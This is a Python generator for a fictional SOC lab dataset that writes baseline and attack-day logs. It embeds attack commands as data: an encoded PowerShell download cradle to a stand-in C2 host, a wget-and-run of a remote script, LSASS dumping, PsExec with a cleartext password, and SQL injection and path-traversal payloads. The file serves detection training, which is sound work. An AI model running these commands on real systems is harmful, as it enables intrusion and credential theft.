#!/usr/bin/env python3
"""
NovaTech Solutions - fabricated SOC lab dataset generator.

Creates the same 2-day story (day 1 = normal baseline, day 2 = attack day) in
three shapes:
  raw/       what devices really write (JSON event logs, syslog, nginx, kv, csv)
  elastic/   ECS-style documents in one _bulk file + an index template
  sentinel/  rows shaped like Microsoft Sentinel tables (SecurityEvent, Syslog...)
  lookups/   asset / user / threat-intel CSVs (lookups, enrich, watchlists)

Everything is deterministic (fixed random seed), so the numbers printed in the
guide match what you will see.  Only the dates move if you pass --start.

    python3 generate_dataset.py                    # day 1 = 2026-03-10 (default)
    python3 generate_dataset.py --start 2026-12-01 # same story, new dates

All IP addresses used for attackers/C2 come from RFC 5737 documentation ranges
(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24). The company and people are fictional.
"""
import argparse, base64, csv, hashlib, json, os, random
from datetime import datetime, timedelta, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
R = random.Random(7)

# ---------------------------------------------------------------- reference data
DOMAIN = "NOVATECH"
UPN = "novatech.example"
USERS = [  # user, full name, dept, title, workstation, ws ip, city
    ("anita.sharma", "Anita Sharma", "Finance", "Accounts Executive", "WS-ANITA", "10.10.2.21"),
    ("rahul.verma", "Rahul Verma", "IT", "System Administrator", "WS-RAHUL", "10.10.2.22"),
    ("priya.nair", "Priya Nair", "HR", "HR Manager", "WS-PRIYA", "10.10.2.23"),
    ("karan.mehta", "Karan Mehta", "Engineering", "Software Developer", "WS-KARAN", "10.10.2.24"),
    ("sneha.iyer", "Sneha Iyer", "Sales", "Sales Lead", "WS-SNEHA", "10.10.2.25"),
]
SERVERS = {
    "WIN-DC01": "10.10.1.10", "WIN-FS01": "10.10.1.20",
    "web-prod-01": "10.10.3.10", "db-prod-01": "10.10.3.20",
}
OFFICE_EGRESS = "203.0.113.5"
WEB_PUBLIC = "203.0.113.10"
FS_PUBLIC = "203.0.113.20"

ATK_SSH = "198.51.100.77"
ATK_WEB = "198.51.100.23"
ATK_RDP = "198.51.100.150"
ATK_SPRAY = "198.51.100.200"
C2 = "192.0.2.50"
EXFIL = "192.0.2.80"
C2_ALT = "192.0.2.66"
TOKEN_THEFT_IP = "192.0.2.77"
SCANNERS = ["198.51.100.11", "198.51.100.45", "198.51.100.99", "198.51.100.180"]
C2_DOMAIN = "cdn-update-svc.com"
TUNNEL_DOMAIN = "cloudsync-dns.net"

BENIGN_DST = [  # ip, app
    ("142.250.183.14", "ssl"), ("13.107.42.14", "ssl"), ("52.96.110.2", "ssl"),
    ("20.190.159.0", "ssl"), ("140.82.112.3", "ssl"), ("151.101.1.69", "ssl"),
    ("104.16.132.229", "ssl"), ("23.45.100.12", "web-browsing"), ("13.107.6.152", "ssl"),
]
BENIGN_DOMAINS = [
    ("www.google.com", "142.250.183.14"), ("outlook.office365.com", "52.96.110.2"),
    ("teams.microsoft.com", "13.107.6.152"), ("login.microsoftonline.com", "20.190.159.0"),
    ("www.linkedin.com", "13.107.42.14"), ("update.googleapis.com", "142.250.183.14"),
    ("timesofindia.indiatimes.com", "23.45.100.12"), ("fs01.novatech.local", "10.10.1.20"),
    ("dc01.novatech.local", "10.10.1.10"), ("www.naukri.com", "104.16.132.229"),
]
DEV_DOMAINS = [("github.com", "140.82.112.3"), ("pypi.org", "151.101.1.69")]

ACTIVITY = {
    4624: "An account was successfully logged on.",
    4625: "An account failed to log on.",
    4648: "A logon was attempted using explicit credentials.",
    4672: "Special privileges assigned to new logon.",
    4688: "A new process has been created.",
    4698: "A scheduled task was created.",
    4720: "A user account was created.",
    4728: "A member was added to a security-enabled global group.",
    1102: "The audit log was cleared.",
    7045: "A service was installed in the system.",
}
LOGON_TYPE_NAME = {2: "Interactive", 3: "Network", 5: "Service", 10: "RemoteInteractive"}


def sha(s):
    return hashlib.sha256(s.encode()).hexdigest().upper()


def iso(ts, ms=True):
    return ts.strftime("%Y-%m-%dT%H:%M:%S") + (f".{ts.microsecond // 1000:03d}" if ms else "") + "Z"


# ---------------------------------------------------------------- generators
class Gen:
    def __init__(self, start):
        self.D = [start, start + timedelta(days=1)]
        self.win, self.sysmon, self.auth, self.web = [], [], [], []
        self.fw, self.dns, self.signin = [], [], []

    def t(self, day, hh, mm=0, ss=0, ms=None):
        ms = R.randint(0, 999) if ms is None else ms
        return self.D[day] + timedelta(hours=hh, minutes=mm, seconds=ss, milliseconds=ms)

    def rt(self, day, h1, h2):
        """random time between hour h1 and h2 on day"""
        return self.D[day] + timedelta(seconds=R.uniform(h1 * 3600, h2 * 3600))

    # ------------------------------------------------ windows security + system
    def w(self, ts, host, eid, **kv):
        ev = {"TimeCreated": ts, "Computer": host,
              "Channel": "System" if eid == 7045 else "Security",
              "Provider": "Service Control Manager" if eid == 7045 else "Microsoft-Windows-Security-Auditing",
              "EventID": eid,
              "Keywords": "Audit Failure" if eid == 4625 else ("Classic" if eid == 7045 else "Audit Success")}
        ev.update(kv)
        self.win.append(ev)
        return ev

    def logon(self, ts, host, user, ltype, ip, ws, auth="Kerberos", domain=DOMAIN):
        self.w(ts, host, 4624, TargetUserName=user, TargetDomainName=domain, LogonType=ltype,
               IpAddress=ip, IpPort=str(R.randint(49152, 65000)) if ip not in ("127.0.0.1", "-") else "0",
               WorkstationName=ws, LogonProcessName="User32" if ltype in (2, 10) else ("Advapi" if ltype == 5 else "Kerberos" if auth == "Kerberos" else "NtLmSsp"),
               AuthenticationPackageName="Negotiate" if ltype in (2, 5, 10) else auth,
               SubjectUserName="-" if ltype == 3 else host + "$")

    def fail(self, ts, host, user, ltype, ip, ws, sub="0xC000006A", auth="NTLM"):
        self.w(ts, host, 4625, TargetUserName=user, TargetDomainName=DOMAIN, LogonType=ltype,
               IpAddress=ip, IpPort=str(R.randint(49152, 65000)) if ip != "127.0.0.1" else "0",
               WorkstationName=ws, Status="0xC000006D", SubStatus=sub,
               FailureReason="Unknown user name or bad password.",
               LogonProcessName="NtLmSsp" if ltype == 3 else "User32",
               AuthenticationPackageName=auth)

    def priv(self, ts, host, user):
        self.w(ts, host, 4672, SubjectUserName=user, SubjectDomainName=DOMAIN,
               PrivilegeList="SeDebugPrivilege SeBackupPrivilege SeRestorePrivilege SeTakeOwnershipPrivilege")

    def proc(self, ts, host, user, image, cmd, parent, sysmon=True, parent_cmd=None, pid=None):
        pid = pid or R.randint(1000, 9999)
        self.w(ts, host, 4688, SubjectUserName=user, SubjectDomainName=DOMAIN,
               NewProcessName=image, CommandLine=cmd, ParentProcessName=parent,
               NewProcessId=hex(pid), TokenElevationType="%%1938")
        if sysmon and host.startswith("WS-"):
            self.sm(ts, host, 1, Image=image, CommandLine=cmd, ParentImage=parent,
                    ParentCommandLine=parent_cmd or parent, User=f"{DOMAIN}\\{user}",
                    ProcessId=pid, Hashes="SHA256=" + sha(image.lower()),
                    IntegrityLevel="High" if "rundll32" in image.lower() else "Medium")

    # ------------------------------------------------ sysmon
    def sm(self, ts, host, eid, **kv):
        ev = {"UtcTime": ts, "Computer": host, "EventID": eid,
              "Channel": "Microsoft-Windows-Sysmon/Operational"}
        ev.update(kv)
        self.sysmon.append(ev)

    # ------------------------------------------------ windows baseline
    def windows_baseline(self):
        apps = {
            "common": [("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", '"chrome.exe"'),
                       ("C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", '"msedge.exe" --profile-directory=Default'),
                       ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", '"OUTLOOK.EXE"'),
                       ("C:\\Program Files\\WindowsApps\\MSTeams\\ms-teams.exe", '"ms-teams.exe"'),
                       ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", '"EXCEL.EXE"'),
                       ("C:\\Windows\\System32\\notepad.exe", '"notepad.exe"')],
            "karan.mehta": [("C:\\Users\\karan.mehta\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", '"Code.exe"'),
                            ("C:\\Program Files\\Git\\cmd\\git.exe", "git.exe pull origin main"),
                            ("C:\\Python312\\python.exe", "python.exe manage.py runserver")],
            "rahul.verma": [("C:\\Windows\\System32\\mmc.exe", '"mmc.exe" C:\\Windows\\system32\\dsa.msc'),
                            ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                             "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\disk_report.ps1")],
        }
        explorer = "C:\\Windows\\explorer.exe"
        for d in (0, 1):
            for user, _, _, _, ws, ip in USERS:
                t0 = self.rt(d, 3.3, 4.2)
                if R.random() < 0.4:  # typo before morning logon
                    self.fail(t0 - timedelta(seconds=R.randint(5, 30)), ws, user, 2, "127.0.0.1", ws, auth="Negotiate")
                self.logon(t0, ws, user, 2, "127.0.0.1", ws)
                for _ in range(R.randint(9, 14)):
                    self.logon(self.rt(d, 4.2, 13), "WIN-FS01", user, 3, ip, ws)
                for _ in range(R.randint(4, 6)):
                    self.logon(self.rt(d, 3.3, 13), "WIN-DC01", user, 3, ip, ws)
                pool = apps["common"] + apps.get(user, [])
                for _ in range(R.randint(8, 12)):
                    img, cmd = R.choice(pool)
                    self.proc(self.rt(d, 3.5, 13), ws, user, img, cmd, explorer)
                # browser network connections (sysmon 3)
                for _ in range(R.randint(12, 18)):
                    dst, _app = R.choice(BENIGN_DST)
                    self.sm(self.rt(d, 3.5, 13), ws, 3, Image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                            User=f"{DOMAIN}\\{user}", Protocol="tcp", SourceIp=ip,
                            SourcePort=R.randint(49152, 65000), DestinationIp=dst, DestinationPort=443)
            # admin.it: RDP to file server + DC admin work
            t = self.rt(d, 5.5, 6.5)
            self.logon(t, "WIN-FS01", "admin.it", 10, "10.10.2.22", "WS-RAHUL")
            self.priv(t + timedelta(milliseconds=40), "WIN-FS01", "admin.it")
            for _ in range(3):
                t = self.rt(d, 4, 12)
                self.logon(t, "WIN-DC01", "admin.it", 3, "10.10.2.22", "WS-RAHUL")
                self.priv(t + timedelta(milliseconds=35), "WIN-DC01", "admin.it")
            # backup service account (nightly)
            t = self.t(d, 20, 30, R.randint(0, 50))
            self.logon(t, "WIN-FS01", "svc_backup", 5, "-", "-")
            self.priv(t + timedelta(milliseconds=30), "WIN-FS01", "svc_backup")
        # day 1: legit onboarding of a new joiner (good false-positive example)
        t = self.t(0, 5, 10, 12)
        self.w(t, "WIN-DC01", 4720, TargetUserName="new.joiner", TargetDomainName=DOMAIN,
               SubjectUserName="admin.it", SubjectDomainName=DOMAIN)
        self.w(t + timedelta(seconds=41), "WIN-DC01", 4728, TargetUserName="Finance-Users",
               MemberName="CN=new.joiner,CN=Users,DC=novatech,DC=local",
               SubjectUserName="admin.it", SubjectDomainName=DOMAIN)

    # ------------------------------------------------ windows attacks
    def windows_attacks(self):
        # day 1 22:05 - RDP brute force from internet against exposed file server
        names = ["administrator", "admin", "user", "test", "backup", "rdpuser"]
        base = self.t(0, 22, 5, 0)
        for i in range(60):
            u = names[i % len(names)]
            self.fail(base + timedelta(seconds=i * 14 + R.randint(0, 5)), "WIN-FS01", u, 3, ATK_RDP, "-",
                      sub="0xC000006A" if u == "administrator" else "0xC0000064")

        # day 2 - phishing -> beacon -> discovery -> creds -> lateral -> persistence -> cleanup
        ws, user, ip = "WS-ANITA", "anita.sharma", "10.10.2.21"
        PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        WORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
        IMPLANT = "C:\\Users\\anita.sharma\\AppData\\Roaming\\svchost-upd.exe"
        CMD = "C:\\Windows\\System32\\cmd.exe"
        word_cmd = f'"WINWORD.EXE" /n "C:\\Users\\anita.sharma\\Downloads\\Invoice_March_2026.docm"'
        self.proc(self.t(1, 9, 12, 31), ws, user, WORD, word_cmd, "C:\\Windows\\explorer.exe")
        payload = f"IEX (New-Object Net.WebClient).DownloadString('http://{C2_DOMAIN}/a.ps1')"
        enc = base64.b64encode(payload.encode("utf-16-le")).decode()
        self.proc(self.t(1, 9, 12, 44), ws, user, PS, f"powershell.exe -nop -w hidden -enc {enc}", WORD,
                  parent_cmd=word_cmd, pid=6612)
        self.sm(self.t(1, 9, 12, 45), ws, 22, Image=PS, QueryName=C2_DOMAIN, QueryResults=C2,
                User=f"{DOMAIN}\\{user}")
        self.sm(self.t(1, 9, 12, 46), ws, 3, Image=PS, User=f"{DOMAIN}\\{user}", Protocol="tcp",
                SourceIp=ip, SourcePort=50211, DestinationIp=C2, DestinationPort=80)
        self.sm(self.t(1, 9, 12, 50), ws, 11, Image=PS, TargetFilename=IMPLANT, User=f"{DOMAIN}\\{user}")
        self.proc(self.t(1, 9, 13, 2), ws, user, IMPLANT, f'"{IMPLANT}"', PS, pid=7120)
        self.sm(self.t(1, 9, 13, 5), ws, 13, Image=IMPLANT, EventType="SetValue",
                TargetObject="HKU\\S-1-5-21-1004336348-1177238915-682003330-1105\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\MSUpdate",
                Details=IMPLANT, User=f"{DOMAIN}\\{user}")
        # discovery
        disc = [("C:\\Windows\\System32\\whoami.exe", "whoami /all"),
                ("C:\\Windows\\System32\\net.exe", "net user /domain"),
                ("C:\\Windows\\System32\\net.exe", 'net group "Domain Admins" /domain'),
                ("C:\\Windows\\System32\\nltest.exe", "nltest /dclist:novatech.local"),
                ("C:\\Windows\\System32\\ipconfig.exe", "ipconfig /all"),
                ("C:\\Windows\\System32\\systeminfo.exe", "systeminfo")]
        t = self.t(1, 9, 40, 2)
        self.proc(t, ws, user, CMD, "cmd.exe /c", IMPLANT)
        for i, (img, c) in enumerate(disc):
            self.proc(t + timedelta(seconds=6 + i * 9), ws, user, img, c, CMD)
        # credential dumping (LSASS via comsvcs.dll)
        RUNDLL = "C:\\Windows\\System32\\rundll32.exe"
        t = self.t(1, 10, 5, 12)
        self.proc(t, ws, user, RUNDLL,
                  "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 724 C:\\Users\\Public\\lsass.dmp full",
                  IMPLANT, pid=5044)
        self.sm(t + timedelta(milliseconds=300), ws, 10, SourceImage=RUNDLL, TargetImage="C:\\Windows\\System32\\lsass.exe",
                GrantedAccess="0x1FFFFF", SourceProcessId=5044, TargetProcessId=724,
                CallTrace="C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\comsvcs.dll+2a1b3",
                User=f"{DOMAIN}\\{user}")
        self.sm(t + timedelta(seconds=2), ws, 11, Image=RUNDLL, TargetFilename="C:\\Users\\Public\\lsass.dmp",
                User=f"{DOMAIN}\\{user}")
        # blocked attempt to second C2 port (fw only)
        # lateral movement with stolen admin.it creds (PsExec)
        t = self.t(1, 10, 29, 50)
        self.proc(t, ws, user, "C:\\Users\\Public\\PsExec.exe",
                  "PsExec.exe \\\\WIN-FS01 -u NOVATECH\\admin.it -p Summer2026! -accepteula cmd.exe", CMD)
        self.w(t + timedelta(seconds=1), ws, 4648, SubjectUserName=user, SubjectDomainName=DOMAIN,
               TargetUserName="admin.it", TargetDomainName=DOMAIN, TargetServerName="WIN-FS01",
               ProcessName="C:\\Users\\Public\\PsExec.exe", IpAddress="10.10.1.20")
        t = self.t(1, 10, 30, 5)
        self.logon(t, "WIN-FS01", "admin.it", 3, ip, ws, auth="NTLM")
        self.priv(t + timedelta(milliseconds=50), "WIN-FS01", "admin.it")
        self.w(t + timedelta(seconds=2), "WIN-FS01", 7045, ServiceName="PSEXESVC",
               ImagePath="%SystemRoot%\\PSEXESVC.exe", ServiceType="user mode service",
               StartType="demand start", AccountName="LocalSystem")
        self.proc(t + timedelta(seconds=4), "WIN-FS01", "admin.it", CMD, "cmd.exe", "C:\\Windows\\PSEXESVC.exe")
        self.proc(t + timedelta(seconds=40), "WIN-FS01", "admin.it", PS,
                  "powershell.exe Compress-Archive -Path D:\\Shares\\Finance -DestinationPath C:\\Users\\Public\\fin.zip", CMD)
        t = self.t(1, 10, 41, 10)
        self.logon(t, "WIN-DC01", "admin.it", 3, ip, ws, auth="NTLM")
        self.priv(t + timedelta(milliseconds=45), "WIN-DC01", "admin.it")
        self.w(self.t(1, 10, 42, 30), "WIN-DC01", 4720, TargetUserName="helpdesk.temp", TargetDomainName=DOMAIN,
               SubjectUserName="admin.it", SubjectDomainName=DOMAIN)
        self.w(self.t(1, 10, 42, 55), "WIN-DC01", 4728, TargetUserName="Domain Admins",
               MemberName="CN=helpdesk.temp,CN=Users,DC=novatech,DC=local",
               SubjectUserName="admin.it", SubjectDomainName=DOMAIN)
        # persistence: scheduled task
        t = self.t(1, 10, 50, 20)
        self.proc(t, ws, user, "C:\\Windows\\System32\\schtasks.exe",
                  f'schtasks.exe /create /tn "\\Microsoft\\Windows\\UpdateCheck" /tr "{IMPLANT}" /sc onlogon /f', CMD)
        self.w(t + timedelta(milliseconds=600), ws, 4698, SubjectUserName=user, SubjectDomainName=DOMAIN,
               TaskName="\\Microsoft\\Windows\\UpdateCheck")
        # anti-forensics
        self.w(self.t(1, 11, 52, 3), "WIN-FS01", 1102, SubjectUserName="admin.it", SubjectDomainName=DOMAIN)

        # first 10 beacons also seen by sysmon
        for i in range(10):
            bt = self.t(1, 9, 15, 10) + timedelta(seconds=i * 60 + R.randint(-3, 3))
            self.sm(bt, ws, 3, Image=IMPLANT, User=f"{DOMAIN}\\{user}", Protocol="tcp", SourceIp=ip,
                    SourcePort=R.randint(49152, 65000), DestinationIp=C2, DestinationPort=443)

    # ------------------------------------------------ linux auth.log
    def a(self, ts, host, prog, pid, msg):
        self.auth.append({"ts": ts, "host": host, "prog": prog, "pid": pid, "msg": msg})

    def linux(self):
        for d in (0, 1):
            for host in ("web-prod-01", "db-prod-01"):
                for h in range(24):
                    t = self.t(d, h, 17, 1)
                    pid = R.randint(20000, 30000)
                    self.a(t, host, "CRON", pid, "pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)")
                    self.a(t + timedelta(seconds=1), host, "CRON", pid, "pam_unix(cron:session): session closed for user root")
                for _ in range(3):  # admin logins
                    t = self.rt(d, 4, 12)
                    pid, port = R.randint(2000, 9000), R.randint(50000, 60000)
                    self.a(t, host, "sshd", pid, f"Accepted publickey for rahul.verma from 10.10.2.22 port {port} ssh2: ED25519 SHA256:q2Xh8kz0VtYwqk1mXbq7Q5dD3m8Yc1R0sLx4c9Hn1aE")
                    self.a(t + timedelta(milliseconds=80), host, "sshd", pid, "pam_unix(sshd:session): session opened for user rahul.verma(uid=1001) by rahul.verma(uid=0)")
                    c = R.choice(["/usr/bin/systemctl restart nginx", "/usr/bin/apt update", "/usr/bin/journalctl -u nginx --since today",
                                  "/usr/bin/systemctl status postgresql", "/usr/bin/df -h"])
                    self.a(t + timedelta(seconds=R.randint(20, 90)), host, "sudo", None,
                           f"rahul.verma : TTY=pts/0 ; PWD=/home/rahul.verma ; USER=root ; COMMAND={c}")
                    self.a(t + timedelta(seconds=R.randint(300, 900)), host, "sshd", pid, "pam_unix(sshd:session): session closed for user rahul.verma")
            # internet background noise against the public web server
            for sip in SCANNERS:
                t = self.rt(d, 0, 23)
                for _ in range(R.randint(4, 8)):
                    u = R.choice(["admin", "oracle", "test", "ubuntu", "git", "root"])
                    pid, port = R.randint(2000, 9000), R.randint(30000, 65000)
                    t += timedelta(seconds=R.randint(2, 6))
                    if u == "root":
                        self.a(t, "web-prod-01", "sshd", pid, f"Failed password for root from {sip} port {port} ssh2")
                    else:
                        self.a(t, "web-prod-01", "sshd", pid, f"Invalid user {u} from {sip} port {port}")
                        self.a(t + timedelta(milliseconds=900), "web-prod-01", "sshd", pid, f"Failed password for invalid user {u} from {sip} port {port} ssh2")
        # ---- attack: SSH brute force -> success -> backdoor (day 2, 02:10 UTC)
        plan = ["root"] * 30 + ["admin"] * 20 + ["ubuntu"] * 20 + ["test"] * 15 + ["oracle"] * 15 + ["deploy"] * 20
        t = self.t(1, 2, 10, 0)
        for u in plan:
            t += timedelta(milliseconds=R.randint(6500, 7800))
            pid, port = R.randint(2000, 9000), R.randint(30000, 65000)
            if u in ("root", "deploy"):
                self.a(t, "web-prod-01", "sshd", pid, f"Failed password for {u} from {ATK_SSH} port {port} ssh2")
            else:
                self.a(t - timedelta(milliseconds=700), "web-prod-01", "sshd", pid, f"Invalid user {u} from {ATK_SSH} port {port}")
                self.a(t, "web-prod-01", "sshd", pid, f"Failed password for invalid user {u} from {ATK_SSH} port {port} ssh2")
        H = "web-prod-01"
        self.a(self.t(1, 2, 24, 51), H, "sshd", 4388, f"Accepted password for deploy from {ATK_SSH} port 53321 ssh2")
        self.a(self.t(1, 2, 24, 51, 90), H, "sshd", 4388, "pam_unix(sshd:session): session opened for user deploy(uid=1002) by deploy(uid=0)")
        pre = "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND="
        self.a(self.t(1, 2, 26, 10), H, "sudo", None, pre + f"/usr/bin/wget http://{C2}/x.sh -O /tmp/x.sh")
        self.a(self.t(1, 2, 26, 25), H, "sudo", None, pre + "/bin/bash /tmp/x.sh")
        self.a(self.t(1, 2, 27, 2), H, "sudo", None, pre + "/usr/sbin/useradd -m -s /bin/bash sysupdate")
        self.a(self.t(1, 2, 27, 2, 400), H, "useradd", 4411, "new user: name=sysupdate, UID=1003, GID=1003, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/0")
        self.a(self.t(1, 2, 27, 30), H, "sudo", None, pre + "/usr/sbin/usermod -aG sudo sysupdate")
        self.a(self.t(1, 2, 27, 30, 300), H, "usermod", 4420, "add 'sysupdate' to group 'sudo'")
        self.a(self.t(1, 2, 28, 5), H, "sudo", None, pre + "/usr/bin/crontab /tmp/cron.txt")
        self.a(self.t(1, 2, 28, 5, 200), H, "crontab", 4430, "(root) REPLACE (root)")
        self.a(self.t(1, 2, 29, 40), H, "sshd", 4388, "pam_unix(sshd:session): session closed for user deploy")
        self.a(self.t(1, 4, 2, 13), H, "sshd", 5120, f"Accepted password for sysupdate from {ATK_SSH} port 41022 ssh2")
        self.a(self.t(1, 4, 2, 13, 70), H, "sshd", 5120, "pam_unix(sshd:session): session opened for user sysupdate(uid=1003) by sysupdate(uid=0)")
        self.a(self.t(1, 4, 9, 44), H, "sshd", 5120, "pam_unix(sshd:session): session closed for user sysupdate")

    # ------------------------------------------------ nginx
    def nginx(self):
        prefixes = ["49.36", "103.21", "106.51", "117.96", "152.58", "122.161", "27.61"]
        clients = [f"{R.choice(prefixes)}.{R.randint(1, 254)}.{R.randint(1, 254)}" for _ in range(300)]
        uas = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
               "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
               "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
               "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"]
        pages = [("/", 0.18), ("/products", 0.15), ("/products?id={id}", 0.2), ("/cart", 0.06), ("/login", 0.05),
                 ("/api/v1/items", 0.1), ("/static/css/main.css", 0.09), ("/static/js/app.js", 0.09),
                 ("/static/img/logo.png", 0.06), ("/contact", 0.02)]
        for d in (0, 1):
            for _ in range(1600):
                hr = R.choice([R.uniform(3, 18)] * 4 + [R.uniform(0, 24)])
                ts = self.D[d] + timedelta(seconds=hr * 3600)
                path = R.choices([p for p, _ in pages], [w for _, w in pages])[0].replace("{id}", str(R.randint(1, 250)))
                method, status = "GET", 200
                if path == "/login" and R.random() < 0.5:
                    method, status = "POST", 302
                r = R.random()
                if path.startswith("/static") and r < 0.35:
                    status = 304
                elif r < 0.02:
                    status, path = 404, R.choice(["/favicon.ico", "/product", "/offers", "/robots.txt"])
                elif r < 0.023:
                    status = 500
                size = 0 if status in (304, 302) else (R.randint(150, 400) if status in (404, 500) else R.randint(800, 48000))
                self.web.append({"ts": ts, "ip": R.choice(clients), "method": method, "uri": path, "status": status,
                                 "bytes": size, "ref": "-" if R.random() < 0.5 else "https://www.google.com/",
                                 "ua": R.choice(uas)})
            for _ in range(25):
                self.web.append({"ts": self.rt(d, 0, 24), "ip": "66.249.66." + str(R.randint(1, 200)), "method": "GET",
                                 "uri": R.choice(["/", "/products", "/robots.txt", "/sitemap.xml"]), "status": 200,
                                 "bytes": R.randint(300, 20000), "ref": "-",
                                 "ua": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"})
        # attack day 05:30 UTC: nikto -> sqlmap -> path traversal
        t = self.t(1, 5, 30, 0)
        nikto = ["/admin/", "/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/server-status", "/backup.zip",
                 "/config.php.bak", "/admin/login.php", "/.htaccess", "/cgi-bin/test.cgi", "/db.sql", "/.DS_Store",
                 "/old/", "/test/", "/console", "/actuator/env", "/.aws/credentials"]
        for i in range(90):
            p = nikto[i % len(nikto)] if i < 54 else f"/{R.choice(['admin','bak','old','tmp','dev'])}{i}.php"
            t += timedelta(milliseconds=R.randint(1200, 2400))
            st = 403 if p == "/server-status" else 404
            self.web.append({"ts": t, "ip": ATK_WEB, "method": "GET", "uri": p, "status": st, "bytes": R.randint(150, 200), "ref": "-",
                             "ua": f"Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:{i + 1:06d})"})
        t = self.t(1, 5, 34, 0)
        sqli = ["1'", "1 AND 1=1", "1 AND 1=2", "1' OR '1'='1", "1' OR 1=1-- -", "1 UNION SELECT NULL--",
                "1 UNION SELECT NULL,NULL--", "1 UNION SELECT username,password FROM users--", "1 AND SLEEP(5)",
                "1;WAITFOR DELAY '0:0:5'--", "1 ORDER BY 10--", "1' AND extractvalue(1,concat(0x7e,version()))--"]
        from urllib.parse import quote
        for i in range(110):
            p = sqli[i % len(sqli)]
            t += timedelta(milliseconds=R.randint(1800, 3000))
            st = 500 if ("'" in p and "OR" not in p) or "extractvalue" in p else 200
            self.web.append({"ts": t, "ip": ATK_WEB, "method": "GET", "uri": "/products?id=" + quote(p, safe="=,()-"),
                             "status": st, "bytes": R.randint(300, 600) if st == 500 else R.randint(9000, 15000),
                             "ref": "-", "ua": "sqlmap/1.8.2#stable (https://sqlmap.org)"})
        t = self.t(1, 5, 40, 0)
        trav = ["../etc/passwd", "../../etc/passwd", "../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
                "....//....//etc/passwd", "../../../../etc/shadow", "../../../../windows/win.ini"]
        for i in range(20):
            p = trav[i % len(trav)]
            t += timedelta(milliseconds=R.randint(2000, 4000))
            st = 200 if (p == "../../../etc/passwd" and i == 2) else R.choice([400, 404])
            self.web.append({"ts": t, "ip": ATK_WEB, "method": "GET", "uri": "/download?file=" + p, "status": st,
                             "bytes": 2847 if st == 200 else R.randint(150, 200), "ref": "-",
                             "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"})

    # ------------------------------------------------ firewall
    def f(self, ts, action, src, sport, dst, dport, proto="tcp", out=0, inn=0, app="ssl", rule="Allow-Web-Out"):
        self.fw.append({"ts": ts, "action": action, "src_ip": src, "src_port": sport, "dst_ip": dst, "dst_port": dport,
                        "proto": proto, "bytes_out": out, "bytes_in": inn, "app": app, "rule": rule})

    def firewall(self):
        for d in (0, 1):
            for user, _, _, _, ws, ip in USERS:
                for _ in range(R.randint(55, 70)):
                    dst, app = R.choice(BENIGN_DST)
                    self.f(self.rt(d, 3.5, 13.5), "allow", ip, R.randint(49152, 65000), dst, 443 if app == "ssl" else 80,
                           out=R.randint(500, 60000), inn=R.randint(2000, 2500000), app=app)
            for _ in range(200):
                self.f(self.rt(d, 0, 24), "allow", f"{R.choice(['49.36','103.21','106.51'])}.{R.randint(1,254)}.{R.randint(1,254)}",
                       R.randint(30000, 65000), WEB_PUBLIC, 443, out=R.randint(500, 3000), inn=R.randint(800, 50000),
                       app="ssl", rule="Allow-Web-In")
            for _ in range(60):
                self.f(self.rt(d, 0, 24), "deny", f"{R.randint(1,223)}.{R.randint(0,255)}.{R.randint(0,255)}.{R.randint(1,254)}",
                       R.randint(30000, 65000), R.choice([WEB_PUBLIC, FS_PUBLIC]), R.choice([23, 445, 1433, 3306, 5900, 8080]),
                       app="unknown", rule="Default-Deny-In")
            for h in (1, 9, 17):  # server updates
                self.f(self.t(d, h, 5, R.randint(0, 59)), "allow", "10.10.3.10", R.randint(40000, 60000), "91.189.91.83", 80,
                       out=R.randint(800, 2000), inn=R.randint(50000, 900000), app="web-browsing", rule="Allow-Server-Updates")
        # day 1 21:40 port scan of the file-server public IP, then RDP brute force
        t = self.t(0, 21, 40, 0)
        ports = sorted(R.sample(range(1, 1025), 400) + [3389])
        for p in ports:
            t += timedelta(milliseconds=R.randint(150, 600))
            ok = p == 3389
            self.f(t, "allow" if ok else "deny", ATK_RDP, R.randint(40000, 60000), FS_PUBLIC, p,
                   app="ms-rdp" if ok else "unknown", rule="NAT-RDP-FS01" if ok else "Default-Deny-In",
                   out=60 if ok else 0, inn=0)
        base = self.t(0, 22, 5, 0)
        for i in range(60):
            self.f(base + timedelta(seconds=i * 14), "allow", ATK_RDP, R.randint(40000, 60000), FS_PUBLIC, 3389,
                   out=R.randint(3000, 5000), inn=R.randint(4000, 6000), app="ms-rdp", rule="NAT-RDP-FS01")
        # day 2: SSH brute force sessions + wget from compromised web server
        t = self.t(1, 2, 10, 0)
        for i in range(40):
